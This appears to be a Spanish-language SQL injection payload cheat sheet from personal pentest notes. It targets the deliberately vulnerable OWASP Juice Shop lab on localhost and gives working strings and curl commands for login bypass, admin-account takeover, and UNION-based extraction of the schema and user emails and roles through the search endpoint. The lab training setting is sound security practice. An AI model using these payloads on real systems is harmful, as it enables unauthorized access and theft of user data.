# Payloads — sqli

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/01-sqli-login.md`, `Projects/juice-shop/findings/02-sqli-search.md`.
> El resto de payloads de esta página no se ha ejecutado.

```bash
BASE=http://localhost:3000
```

## Login (`email`, contexto `'...'`)
| Objetivo | Valor de `email` | Señal |
|---|---|---|
| Detección | `'` | 500 con `SQLITE_ERROR` |
| Oráculo verdadero | `' OR 1=1--` | 200 + token (primera fila) |
| Oráculo falso | `' OR 1=2--` | 401 |
| Usuario concreto | `admin@juice-sh.op'--` | 200 + token de esa cuenta |
| Por patrón | `' OR email LIKE '%admin%'--` | 200 + token |

```bash
curl -s "$BASE/rest/user/login" -H 'Content-Type: application/json' \
  -d '{"email":"'"'"' OR 1=1--","password":"x"}' | jq .
```

`password` **no** es inyectable: se pasa por MD5 antes de concatenarse.

## Búsqueda (`q`, contexto `(('%...%'`)
La entrada se corta a 200 caracteres. Hay que cerrar comilla y **dos** paréntesis.

| Objetivo | Valor de `q` |
|---|---|
| Detección | `'` |
| Oráculo verdadero / falso | `zzz')) OR 1=1--` / `zzz')) OR 1=2--` |
| Contar columnas | `zzz')) ORDER BY 10--` (sube hasta que falle) |
| UNION (10 columnas) | `zzz')) UNION SELECT '1','2','3','4','5','6',NULL,'8','9','10'--` |
| Versión | `zzz')) UNION SELECT '1',sqlite_version(),'3','4','5','6',NULL,'8','9','10'--` |
| Una tabla del esquema | `zzz')) UNION SELECT '1',name,sql,'4','5','6',NULL,'8','9','10' FROM sqlite_master WHERE name='Users'--` |
| Una sola fila | `zzz')) UNION SELECT '1',email,role,'4','5','6',NULL,'8','9','10' FROM Users WHERE id=1--` |

La columna 7 (`alternateImages`) pasa por `JSON.parse` si es texto: déjala en
`NULL`. Versiones anteriores tienen 9 columnas; confirma siempre con `ORDER BY`.

```bash
curl -sG "$BASE/rest/products/search" --data-urlencode \
  "q=zzz')) UNION SELECT '1',sqlite_version(),'3','4','5','6',NULL,'8','9','10'--" | jq '.data[0].name'
```

No uses consultas apiladas ni `UPDATE`/`DELETE`/`DROP`.

Primitivas: `primitives/by-class/sqli/`. Fuentes: PayloadsAllTheThings (SQLite
Injection), PortSwigger SQLi cheat sheet, `/usr/share/seclists`.
